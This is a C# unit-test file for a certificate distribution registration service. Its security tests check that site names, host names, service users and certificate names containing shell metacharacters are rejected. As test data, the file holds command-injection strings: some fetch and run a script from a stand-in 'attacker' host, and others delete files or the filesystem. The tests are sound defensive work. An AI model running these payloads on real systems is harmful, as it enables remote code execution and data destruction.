using AutoCert.Distribution.Registry;

using Xunit;

namespace AutoCert.Distribution.Tests;

public sealed class DistributionRegistrationServiceTests
{
    private static DistributionTargetRegistration ValidRegistration(string cert = "example-com", string targetType = WellKnownTargetTypes.Null)
        => new()
        {
            CertificateName = cert,
            TargetType = targetType,
            Parameters = new Dictionary<string, string> { ["hostName"] = "example.com" }
        };

    [Fact]
    public async Task RegisterAsync_AssignsIdAndTimestampsAndPersists()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var before = DateTimeOffset.UtcNow.AddSeconds(-1);
        var target = await service.RegisterAsync(ValidRegistration(), TestContext.Current.CancellationToken);

        Assert.False(string.IsNullOrEmpty(target.Id));
        Assert.Equal("example-com", target.CertificateName);
        Assert.Equal(WellKnownTargetTypes.Null, target.TargetType);
        Assert.True(target.CreatedAtUtc >= before);
        Assert.Equal(target.CreatedAtUtc, target.UpdatedAtUtc);
        Assert.True(target.Enabled);
        Assert.Single(registry.Entries);
        Assert.Same(target, registry.Entries[0]);
    }

    [Fact]
    public async Task RegisterAsync_TrimsWhitespaceOnRequiredFields()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "  example-com  ",
                TargetType = "  " + WellKnownTargetTypes.AzureAppService + "  ",
                SubscriptionId = "  sub-1  "
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("example-com", target.CertificateName);
        Assert.Equal(WellKnownTargetTypes.AzureAppService, target.TargetType);
        Assert.Equal("sub-1", target.SubscriptionId);
    }

    [Fact]
    public async Task RegisterAsync_ThrowsWhenCertificateNameMissing()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration { CertificateName = "", TargetType = WellKnownTargetTypes.Null };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task RegisterAsync_ThrowsWhenTargetTypeMissing()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration { CertificateName = "example-com", TargetType = "" };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task ListAsync_WithoutName_ReturnsAll()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);
        await service.RegisterAsync(ValidRegistration("a"), TestContext.Current.CancellationToken);
        await service.RegisterAsync(ValidRegistration("b"), TestContext.Current.CancellationToken);

        var all = await service.ListAsync(cancellationToken: TestContext.Current.CancellationToken);

        Assert.Equal(2, all.Count);
    }

    [Fact]
    public async Task ListAsync_WithName_ReturnsOnlyMatching_CaseInsensitive()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);
        await service.RegisterAsync(ValidRegistration("Example-Com"), TestContext.Current.CancellationToken);
        await service.RegisterAsync(ValidRegistration("other"), TestContext.Current.CancellationToken);

        var filtered = await service.ListAsync("EXAMPLE-COM", cancellationToken: TestContext.Current.CancellationToken);

        var only = Assert.Single(filtered);
        Assert.Equal("Example-Com", only.CertificateName);
    }

    [Fact]
    public async Task RegisterAsync_DefaultsVaultNameToEmptyWhenNotProvided()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var target = await service.RegisterAsync(ValidRegistration(), TestContext.Current.CancellationToken);

        Assert.Equal(string.Empty, target.VaultName);
    }

    [Fact]
    public async Task RegisterAsync_TrimsVaultName()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.Null, VaultName = "  kv-a  " },
            TestContext.Current.CancellationToken);

        Assert.Equal("kv-a", target.VaultName);
    }

    [Fact]
    public async Task ListAsync_WithNameAndVault_ReturnsOnlyThatVaultsRegistration()
    {
        // Same certificate name in two different vaults must not cross-wire distribution: listing
        // "example-com" scoped to "kv-a" must not also return "example-com" registered under "kv-b".
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.Null, VaultName = "kv-a" },
            TestContext.Current.CancellationToken);
        await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.Null, VaultName = "kv-b" },
            TestContext.Current.CancellationToken);

        var filtered = await service.ListAsync("example-com", "kv-a", TestContext.Current.CancellationToken);

        var only = Assert.Single(filtered);
        Assert.Equal("kv-a", only.VaultName);
    }

    [Fact]
    public async Task ListAsync_WithNameOnly_MatchesAcrossEveryVault()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.Null, VaultName = "kv-a" },
            TestContext.Current.CancellationToken);
        await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.Null, VaultName = "kv-b" },
            TestContext.Current.CancellationToken);

        var all = await service.ListAsync("example-com", cancellationToken: TestContext.Current.CancellationToken);

        Assert.Equal(2, all.Count);
    }

    [Fact]
    public async Task UnregisterAsync_ReturnsTrueWhenRemoved()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);
        var target = await service.RegisterAsync(ValidRegistration(), TestContext.Current.CancellationToken);

        var removed = await service.UnregisterAsync(target.CertificateName, target.Id, TestContext.Current.CancellationToken);

        Assert.True(removed);
        Assert.Empty(registry.Entries);
    }

    [Fact]
    public async Task UnregisterAsync_ReturnsFalseWhenNotFound()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var removed = await service.UnregisterAsync("example-com", "nope", TestContext.Current.CancellationToken);

        Assert.False(removed);
    }

    [Fact]
    public async Task UpdateAsync_ReturnsNullWhenNotFound()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var result = await service.UpdateAsync(
            "example-com",
            "nope",
            new DistributionTargetUpdate { Enabled = true },
            TestContext.Current.CancellationToken);

        Assert.Null(result);
    }

    [Fact]
    public async Task UpdateAsync_PreservesImmutableAndStatusFields_OverwritesEditableFields()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(ValidRegistration(), TestContext.Current.CancellationToken);
        var withStatus = target.WithLastRun(DistributionOutcome.Succeeded, DateTimeOffset.UtcNow, null);
        await registry.UpdateAsync(withStatus, TestContext.Current.CancellationToken);

        var updated = await service.UpdateAsync(
            target.CertificateName,
            target.Id,
            new DistributionTargetUpdate
            {
                SubscriptionId = "new-sub",
                ResourceGroup = "new-rg",
                ResourceName = "new-site",
                Parameters = new Dictionary<string, string> { ["k"] = "v" },
                Tags = new Dictionary<string, string> { ["t"] = "v" },
                Enabled = false
            },
            TestContext.Current.CancellationToken);

        Assert.NotNull(updated);
        Assert.Equal(target.Id, updated.Id);
        Assert.Equal(target.CertificateName, updated.CertificateName);
        Assert.Equal(target.TargetType, updated.TargetType);
        Assert.Equal(target.CreatedAtUtc, updated.CreatedAtUtc);
        Assert.Equal(DistributionOutcome.Succeeded, updated.LastOutcome);
        Assert.NotNull(updated.LastRunUtc);

        Assert.Equal("new-sub", updated.SubscriptionId);
        Assert.Equal("new-rg", updated.ResourceGroup);
        Assert.Equal("new-site", updated.ResourceName);
        Assert.Equal("v", updated.Parameters["k"]);
        Assert.Equal("v", updated.Tags["t"]);
        Assert.False(updated.Enabled);
        Assert.True(updated.UpdatedAtUtc > target.UpdatedAtUtc);
    }

    [Fact]
    public async Task RegisterAsync_ParametersAreCaseInsensitive()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = WellKnownTargetTypes.AzureAppService,
                Parameters = new Dictionary<string, string> { ["hostName"] = "example.com" }
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("example.com", target.Parameters["HOSTNAME"]);
    }

    // ========================================================================
    // SEC-02: siteName/hostName allow-list for the Windows IIS target types
    // ========================================================================

    [Theory]
    [InlineData(WellKnownTargetTypes.ArcWindowsIis)]
    [InlineData(WellKnownTargetTypes.AzureVmWindowsIis)]
    public async Task RegisterAsync_ThrowsWhenSiteNameContainsShellMetacharacters(string targetType)
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration
        {
            CertificateName = "example-com",
            TargetType = targetType,
            Parameters = new Dictionary<string, string> { ["siteName"] = "$(iwr http://attacker/p.ps1 | iex)" }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Theory]
    [InlineData("`whoami`")]
    [InlineData("\"; Remove-Item C:\\ -Recurse -Force #")]
    [InlineData("site;evil")]
    public async Task RegisterAsync_ThrowsWhenSiteNameContainsOtherMetacharacters(string maliciousSiteName)
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration
        {
            CertificateName = "example-com",
            TargetType = WellKnownTargetTypes.ArcWindowsIis,
            Parameters = new Dictionary<string, string> { ["siteName"] = maliciousSiteName }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task RegisterAsync_ThrowsWhenHostNameIsNotAValidDnsName()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration
        {
            CertificateName = "example-com",
            TargetType = WellKnownTargetTypes.AzureVmWindowsIis,
            Parameters = new Dictionary<string, string> { ["hostName"] = "$(iwr http://attacker/p.ps1 | iex)" }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task RegisterAsync_AllowsWellFormedSiteNameAndHostName()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = WellKnownTargetTypes.ArcWindowsIis,
                Parameters = new Dictionary<string, string>
                {
                    ["siteName"] = "Default Web Site",
                    ["hostName"] = "api.contoso.com"
                }
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("Default Web Site", target.Parameters["siteName"]);
        Assert.Equal("api.contoso.com", target.Parameters["hostName"]);
    }

    [Fact]
    public async Task RegisterAsync_IgnoresSiteNameShapeForNonWindowsIisTargetTypes()
    {
        // "siteName" isn't a parameter any other distributor reads, but a value that would be
        // rejected for arc.windows.iis/azure.vm.windows.iis must not be rejected for a target type
        // that never reaches Bind-Cert.ps1 in the first place.
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = WellKnownTargetTypes.AzureAppService,
                Parameters = new Dictionary<string, string> { ["siteName"] = "$(not evaluated here)" }
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("$(not evaluated here)", target.Parameters["siteName"]);
    }

    [Fact]
    public async Task UpdateAsync_ThrowsWhenSiteNameContainsShellMetacharacters()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);
        var target = await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.ArcWindowsIis },
            TestContext.Current.CancellationToken);

        var request = new DistributionTargetUpdate
        {
            Parameters = new Dictionary<string, string> { ["siteName"] = "$(iwr http://attacker/p.ps1 | iex)" }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.UpdateAsync(target.CertificateName, target.Id, request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task UpdateAsync_ThrowsEvenWhenTheMaliciousKeyIsDifferentlyCased()
    {
        // Regression test for a case-sensitivity bypass: validation must run against the same
        // case-insensitive view AzureArcWindowsDistributor/AzureVirtualMachineWindowsDistributor
        // actually read at distribution time, not the raw request dictionary — otherwise "SiteName"
        // (any casing other than the canonical "siteName") would sail through validation here but
        // still be picked up as the site to bind on the target machine.
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);
        var target = await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.AzureVmWindowsIis },
            TestContext.Current.CancellationToken);

        var request = new DistributionTargetUpdate
        {
            Parameters = new Dictionary<string, string> { ["SiteName"] = "$(iwr http://attacker/p.ps1 | iex)" }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.UpdateAsync(target.CertificateName, target.Id, request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task UpdateAsync_AllowsWellFormedSiteNameAndHostName()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);
        var target = await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.ArcWindowsIis },
            TestContext.Current.CancellationToken);

        var updated = await service.UpdateAsync(
            target.CertificateName,
            target.Id,
            new DistributionTargetUpdate
            {
                Parameters = new Dictionary<string, string> { ["siteName"] = "Default Web Site", ["hostName"] = "api.contoso.com" }
            },
            TestContext.Current.CancellationToken);

        Assert.NotNull(updated);
        Assert.Equal("Default Web Site", updated.Parameters["siteName"]);
    }

    // ========================================================================
    // serviceUser shape check for the Linux target types (Key Vault extension ACLs)
    // ========================================================================

    [Theory]
    [InlineData(WellKnownTargetTypes.ArcLinuxNginx)]
    [InlineData(WellKnownTargetTypes.ArcLinuxApache2)]
    [InlineData(WellKnownTargetTypes.AzureVmLinuxNginx)]
    [InlineData(WellKnownTargetTypes.AzureVmLinuxApache2)]
    public async Task RegisterAsync_AllowsWellFormedServiceUser(string targetType)
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = targetType,
                Parameters = new Dictionary<string, string> { ["serviceUser"] = "www-data" }
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("www-data", target.Parameters["serviceUser"]);
    }

    [Theory]
    [InlineData("www data")]
    [InlineData("www-data;rm -rf /")]
    [InlineData("Www-Data")]
    [InlineData("-www-data")]
    public async Task RegisterAsync_ThrowsWhenServiceUserIsNotAValidPosixName(string serviceUser)
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration
        {
            CertificateName = "example-com",
            TargetType = WellKnownTargetTypes.ArcLinuxNginx,
            Parameters = new Dictionary<string, string> { ["serviceUser"] = serviceUser }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task RegisterAsync_BlankServiceUser_IsAllowed()
    {
        // Blank is the documented "no ACL granted" default, not an error — the reload script fails
        // loudly with a permission error instead, rather than the bot guessing a per-distro default.
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.ArcLinuxNginx },
            TestContext.Current.CancellationToken);

        Assert.False(target.Parameters.ContainsKey("serviceUser"));
    }

    [Fact]
    public async Task RegisterAsync_IgnoresServiceUserShapeForNonLinuxTargetTypes()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = WellKnownTargetTypes.AzureAppService,
                Parameters = new Dictionary<string, string> { ["serviceUser"] = "Not A Valid Name" }
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("Not A Valid Name", target.Parameters["serviceUser"]);
    }

    [Fact]
    public async Task UpdateAsync_ThrowsWhenServiceUserIsNotAValidPosixName()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);
        var target = await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.AzureVmLinuxApache2 },
            TestContext.Current.CancellationToken);

        var request = new DistributionTargetUpdate
        {
            Parameters = new Dictionary<string, string> { ["serviceUser"] = "www data" }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.UpdateAsync(target.CertificateName, target.Id, request, TestContext.Current.CancellationToken));
    }

    // ========================================================================
    // "services" shape check for the Linux target types (which web server(s) to reload)
    // ========================================================================

    [Theory]
    [InlineData(WellKnownTargetTypes.ArcLinux)]
    [InlineData(WellKnownTargetTypes.AzureVmLinux)]
    [InlineData(WellKnownTargetTypes.ArcLinuxNginx)]
    public async Task RegisterAsync_AllowsWellFormedServices(string targetType)
    {
        // The unified types are the only ones new registrations should ever use, but a legacy
        // per-webserver type must keep validating too — LinuxServices.ResolveServices lets an
        // explicit "services" parameter override a legacy type's implied single service.
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = targetType,
                Parameters = new Dictionary<string, string> { ["services"] = "[\"nginx\",\"apache2\"]" }
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("[\"nginx\",\"apache2\"]", target.Parameters["services"]);
    }

    [Fact]
    public async Task RegisterAsync_NoServicesParameter_IsAllowed()
    {
        // Zero services is the documented "extension-only delivery" default, not an error.
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.ArcLinux },
            TestContext.Current.CancellationToken);

        Assert.False(target.Parameters.ContainsKey("services"));
    }

    [Fact]
    public async Task RegisterAsync_ThrowsWhenServicesContainsUnknownService()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration
        {
            CertificateName = "example-com",
            TargetType = WellKnownTargetTypes.ArcLinux,
            Parameters = new Dictionary<string, string> { ["services"] = "[\"nginx\",\"haproxy\"]" }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task RegisterAsync_ThrowsWhenServicesIsMalformedJson()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration
        {
            CertificateName = "example-com",
            TargetType = WellKnownTargetTypes.ArcLinux,
            Parameters = new Dictionary<string, string> { ["services"] = "not-json" }
        };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    // ========================================================================
    // SEC-03: certificateName allow-list — enforced at registration for every target type, since
    // it's interpolated unquoted into the Linux run-command wrapper regardless of which
    // distributor eventually handles the target.
    // ========================================================================

    [Theory]
    [InlineData("$(iwr http://attacker/p.sh | sh)")]
    [InlineData("`whoami`")]
    [InlineData("cert;rm -rf /")]
    [InlineData("cert name with spaces")]
    [InlineData("cert.name")]
    [InlineData("cert_name")]
    public async Task RegisterAsync_ThrowsWhenCertificateNameIsNotAValidKeyVaultShapedName(string certificateName)
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration { CertificateName = certificateName, TargetType = WellKnownTargetTypes.Null };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task RegisterAsync_ThrowsWhenCertificateNameExceeds127Characters()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration { CertificateName = new string('a', 128), TargetType = WellKnownTargetTypes.Null };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Theory]
    [InlineData("example-com")]
    [InlineData("Example-Com-123")]
    public async Task RegisterAsync_AllowsWellFormedCertificateName(string certificateName)
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration { CertificateName = certificateName, TargetType = WellKnownTargetTypes.Null },
            TestContext.Current.CancellationToken);

        Assert.Equal(certificateName, target.CertificateName);
    }

    [Theory]
    [InlineData("Contoso", "contoso")]
    [InlineData("fabrikam-team", "fabrikam-team")]
    public async Task RegisterAsync_NormalizesScopeToLowercase(string scope, string expected)
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = WellKnownTargetTypes.Null,
                Scope = scope
            },
            TestContext.Current.CancellationToken);

        Assert.Equal(expected, target.Scope);
    }

    [Fact]
    public async Task RegisterAsync_LeavesScopeNullWhenNotProvided()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var target = await service.RegisterAsync(ValidRegistration(), TestContext.Current.CancellationToken);

        Assert.Null(target.Scope);
    }

    [Theory]
    [InlineData("has spaces")]
    [InlineData("has_underscore")]
    [InlineData("-leading-hyphen")]
    public async Task RegisterAsync_RejectsInvalidScopeShape(string scope)
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var request = new DistributionTargetRegistration { CertificateName = "example-com", TargetType = WellKnownTargetTypes.Null, Scope = scope };

        await Assert.ThrowsAsync<ArgumentException>(() => service.RegisterAsync(request, TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task UpdateAsync_UpdatesAndNormalizesScope()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(ValidRegistration(), TestContext.Current.CancellationToken);

        var updated = await service.UpdateAsync(
            target.CertificateName,
            target.Id,
            new DistributionTargetUpdate { Scope = "Contoso" },
            TestContext.Current.CancellationToken);

        Assert.NotNull(updated);
        Assert.Equal("contoso", updated.Scope);
    }

    [Fact]
    public async Task UpdateAsync_RejectsInvalidScopeShape()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        var target = await service.RegisterAsync(ValidRegistration(), TestContext.Current.CancellationToken);

        await Assert.ThrowsAsync<ArgumentException>(() => service.UpdateAsync(
            target.CertificateName,
            target.Id,
            new DistributionTargetUpdate { Scope = "has spaces" },
            TestContext.Current.CancellationToken));
    }

    [Fact]
    public async Task RegisterAsync_ThrowsWhenIdenticalRegistrationAlreadyExists()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        await service.RegisterAsync(ValidRegistration(targetType: WellKnownTargetTypes.ArcWindows), TestContext.Current.CancellationToken);

        await Assert.ThrowsAsync<DuplicateDistributionTargetException>(() =>
            service.RegisterAsync(ValidRegistration(targetType: WellKnownTargetTypes.ArcWindows), TestContext.Current.CancellationToken));

        Assert.Single(registry.Entries);
    }

    [Fact]
    public async Task RegisterAsync_AllowsSameResourceWithDifferentParameters()
    {
        // Two IIS sites on one machine are two automations, not a duplicate.
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        DistributionTargetRegistration ForSite(string site) => new()
        {
            CertificateName = "example-com",
            TargetType = WellKnownTargetTypes.ArcWindows,
            ResourceName = "web01",
            Parameters = new Dictionary<string, string> { ["services"] = "[\"iis\"]", ["siteName"] = site }
        };

        await service.RegisterAsync(ForSite("Site A"), TestContext.Current.CancellationToken);
        await service.RegisterAsync(ForSite("Site B"), TestContext.Current.CancellationToken);

        Assert.Equal(2, registry.Entries.Count);
    }

    [Fact]
    public async Task RegisterAsync_AllowsSameResourceForDifferentCertificate()
    {
        var registry = new InMemoryDistributionTargetRegistry();
        var service = new DistributionRegistrationService(registry);

        await service.RegisterAsync(ValidRegistration("one-example-com", WellKnownTargetTypes.ArcWindows), TestContext.Current.CancellationToken);
        await service.RegisterAsync(ValidRegistration("two-example-com", WellKnownTargetTypes.ArcWindows), TestContext.Current.CancellationToken);

        Assert.Equal(2, registry.Entries.Count);
    }

    [Fact]
    public async Task RegisterAsync_WindowsRdGatewayService_IsAccepted()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = WellKnownTargetTypes.AzureVmWindows,
                Parameters = new Dictionary<string, string> { ["services"] = "[\"rdgateway\"]" }
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("[\"rdgateway\"]", target.Parameters["services"]);
    }

    [Fact]
    public async Task RegisterAsync_WindowsRdsDeploymentService_IsAccepted()
    {
        var service = new DistributionRegistrationService(new InMemoryDistributionTargetRegistry());

        var target = await service.RegisterAsync(
            new DistributionTargetRegistration
            {
                CertificateName = "example-com",
                TargetType = WellKnownTargetTypes.ArcWindows,
                Parameters = new Dictionary<string, string> { ["services"] = "[\"rdsdeployment\"]" }
            },
            TestContext.Current.CancellationToken);

        Assert.Equal("[\"rdsdeployment\"]", target.Parameters["services"]);
    }
}
